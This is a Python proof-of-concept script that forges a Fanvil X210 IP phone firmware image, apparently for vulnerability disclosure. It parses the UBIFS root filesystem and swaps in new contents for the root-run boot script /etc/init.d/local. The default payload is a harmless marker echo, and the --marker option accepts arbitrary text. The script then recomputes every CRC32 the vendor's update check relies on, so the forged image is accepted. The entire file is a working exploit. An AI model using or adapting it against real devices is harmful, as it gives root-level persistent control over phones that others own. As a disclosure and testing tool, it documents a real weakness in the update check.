#!/usr/bin/env python3
"""Forge a Fanvil X210 (B10-16) firmware image that passes the vendor's update checks.

usage: python -I forge_image.py <vendor.z> <forged.z> [--marker TEXT]

No key, password or vendor tool is needed. What the vendor accepts as "authenticity" is:
  * packet header : PID "6924" at 0x3C (plain text, compared with /etc/product)
  * OTA TypeHdr   : magic 0x7d9f8001, version <= 1, CRC32 over the first 8 bytes
  * OTA AppHdr    : CRC32 over the 0x90 header bytes; kcrc/fcrc = CRC32 of the payloads
All of them are public constants or CRC32 values that this script recomputes.

The attacker change is made inside the UBIFS rootfs: the content of the boot script
`/etc/init.d/local` (run by /etc/init.d/rcS as its last step, S099local, as root) is
replaced. Its single UBIFS data node keeps the same on-flash length, so the UBIFS index,
LEB properties and inode size stay valid; only the node CRC32 changes.

On-flash layout in this image (read off the real nodes, not assumed):
  common header 24 B  magic, crc32, sqnum(8), len(4)@16, node_type(1)@20
  key            16 B  @24: inode(u32), 0x20000000|block(u32), 8 zero bytes
  DATA  (type 1) size(u32)@40, compr_type(u32)@44, data@48   (stored len = node len - 48)
  DENT  (type 2) target inode(u64)@40, type(u8)@49, name_len(u16)@50, name@56 (NUL-terminated)
  INO   (type 0) inode(u64)@40, file size(u64)@48
"""
import argparse
import hashlib
import struct
import sys
import zlib
from pathlib import Path

MAGIC = b"+<_>)<(>*<&>^<%>"
UBI_EC = b"UBI#"
UBI_VID = b"UBI!"
UBIFS_NODE = 0x06101831
# ubifs_node_type values as stored in this image: INO=0, DATA=1, DENT=2 (REF=5, SB=6, MST=7)
INO, DATA, DENT = 0, 1, 2
NODE_SZ = {INO: 160, DATA: 48, DENT: 56}  # header sizes
PEB = 131072
LEB = 126976


def crc_noinv(data: bytes) -> int:
    """Broadcom bcm_crc32_noinv(seed=0xFFFFFFFF): zlib.crc32 without the final XOR."""
    return zlib.crc32(data) ^ 0xFFFFFFFF


def swap32(data: bytes) -> bytes:
    return b"".join(data[i:i + 4][::-1] for i in range(0, len(data), 4))


class Ubi:
    """Minimal UBI/UBIFS reader for one dynamic volume."""

    def __init__(self, img: bytes, vol_id_want: int = 1):
        self.img = img
        self.lebs = {}
        for p in range(0, len(img) - PEB + 1, PEB):
            peb = img[p:p + PEB]
            if peb[:4] != UBI_EC:
                continue
            # UBI headers are big-endian, UBIFS nodes inside the data are little-endian
            vid_off, data_off = struct.unpack_from(">II", peb, 16)
            vid = peb[vid_off:vid_off + 64]
            if vid[:4] != UBI_VID:
                continue
            vol_id, lnum = struct.unpack_from(">II", vid, 8)
            data_size = struct.unpack_from(">I", vid, 20)[0]
            if vol_id != vol_id_want:
                continue
            size = LEB if data_size in (0, 0xFFFFFFFF) else data_size  # 0 = full LEB
            self.lebs[lnum] = (p + data_off, size)

    def nodes(self):
        """Yield (file_offset, node_type, inode, block, node_bytes) for every UBIFS node."""
        for lnum in sorted(self.lebs):
            off, size = self.lebs[lnum]
            pos = 0
            while pos + 24 <= size:
                if self.img[off + pos:off + pos + 4] != struct.pack("<I", UBIFS_NODE):
                    pos += 8
                    continue
                ln = struct.unpack_from("<I", self.img, off + pos + 16)[0]
                ntype = self.img[off + pos + 20]
                if ntype not in NODE_SZ or not NODE_SZ[ntype] <= ln <= min(4096, size - pos):
                    pos += 8
                    continue
                node = self.img[off + pos:off + pos + ln]
                # UBIFS node CRC: Linux crc32() with seed 0xFFFFFFFF, no final inversion
                if crc_noinv(node[8:]) != struct.unpack_from("<I", node, 4)[0]:
                    pos += 8
                    continue
                inum, block = struct.unpack_from("<II", node, 24)
                yield off + pos, ntype, inum, block & 0x1FFFFFFF, node
                pos += (ln + 7) & ~7

    def resolve(self, path: str) -> int:
        inum = 1  # UBIFS root inode
        for part in path.strip("/").split("/"):
            hit = None
            for _off, ntype, parent, _blk, node in self.nodes():
                if ntype != DENT or parent != inum:
                    continue
                nlen = struct.unpack_from("<H", node, 50)[0]
                if node[56:56 + nlen] == part.encode():
                    hit = struct.unpack_from("<Q", node, 40)[0]
                    break
            if hit is None:
                raise SystemExit(f"path component {part!r} not found in UBIFS")
            inum = hit
        return inum


def main() -> None:
    ap = argparse.ArgumentParser()
    ap.add_argument("vendor")
    ap.add_argument("forged")
    ap.add_argument("--marker", default="[B10-16 PoC] attacker script runs as uid=$(id -u)")
    args = ap.parse_args()

    b = bytearray(Path(args.vendor).read_bytes())
    assert b[:16] == MAGIC
    kcrc, ksize, fcrc, fsize = struct.unpack_from(">IIII", b, 0x6C)
    assert 0x100 + ksize + fsize == len(b)
    assert crc_noinv(b[0x100:0x100 + ksize]) == kcrc
    assert crc_noinv(b[0x100 + ksize:]) == fcrc

    base = 0x100 + ksize
    ubi = Ubi(bytes(b[base:]))
    inum = ubi.resolve("/etc/init.d/local")
    ino_size = data = None
    for off, ntype, k0, blk, node in ubi.nodes():
        if k0 != inum:
            continue
        if ntype == INO:
            ino_size = struct.unpack_from("<Q", node, 48)[0]   # file size
        elif ntype == DATA:
            assert data is None, "file has more than one data node"
            assert blk == 0
            data = (off, node)
    off, node = data
    size, ctype = struct.unpack_from("<II", node, 40)
    stored = len(node) - 48
    print(f"/etc/init.d/local: inode {inum}, size {ino_size}; data node @0x{off:x} in the rootfs image: "
          f"compr_type={ctype} (1=LZO) size={size} stored={stored} node_len={len(node)}")

    script = ("#!/bin/sh\n"
              f"echo \"{args.marker}\"\n"
              "exit 0\n").encode("latin1")
    assert len(script) <= min(stored, ino_size), "replacement does not fit"
    new = bytearray(node[:48])
    struct.pack_into("<II", new, 40, stored, 0)                  # uncompressed, same stored length
    filler = b"".join(b"#" * 71 + b"\n" for _ in range(stored // 72 + 1))
    new += (script + filler)[:stored]
    assert len(new) == len(node)
    struct.pack_into("<I", new, 4, crc_noinv(new[8:]))           # UBIFS node CRC32
    b[base + off:base + off + len(node)] = new

    # recompute what the vendor checks (CRC32 values only)
    new_fcrc = crc_noinv(b[base:])
    struct.pack_into(">I", b, 0x6C + 8, new_fcrc)
    hdr = bytearray(b[0x6C:0x6C + 0x94])
    struct.pack_into(">I", hdr, 8, new_fcrc)
    appcrc = crc_noinv(swap32(bytes(hdr[:16])) + bytes(hdr[16:0x90]))
    struct.pack_into(">I", b, 0x6C + 0x90, appcrc)
    b[0x10:0x20] = hashlib.sha256(b[base:]).digest()[:16]        # free-form "digest", only used for dedupe
    Path(args.forged).write_bytes(b)

    out = bytes(b)
    t_magic, t_ver, t_crc = struct.unpack_from(">III", out, 0x60)
    n_kcrc, n_ksize, n_fcrc, n_fsize = struct.unpack_from(">IIII", out, 0x6C)
    print(f"TypeHdr magic=0x{t_magic:08x} version={t_ver} crc=0x{t_crc:08x} "
          f"(calc 0x{crc_noinv(swap32(out[0x60:0x68])):08x})")
    print(f"AppHdr  kcrc=0x{n_kcrc:08x} (calc 0x{crc_noinv(out[0x100:0x100 + n_ksize]):08x}) "
          f"fcrc=0x{n_fcrc:08x} (calc 0x{crc_noinv(out[0x100 + n_ksize:]):08x}, vendor 0x{fcrc:08x}) "
          f"hdr crc=0x{struct.unpack_from('>I', out, 0xFC)[0]:08x}")
    diff = sum(1 for x, y in zip(Path(args.vendor).read_bytes(), out) if x != y)
    print(f"written {args.forged} ({len(out)} bytes); {diff} bytes differ from the vendor image")


if __name__ == "__main__":
    sys.exit(main())
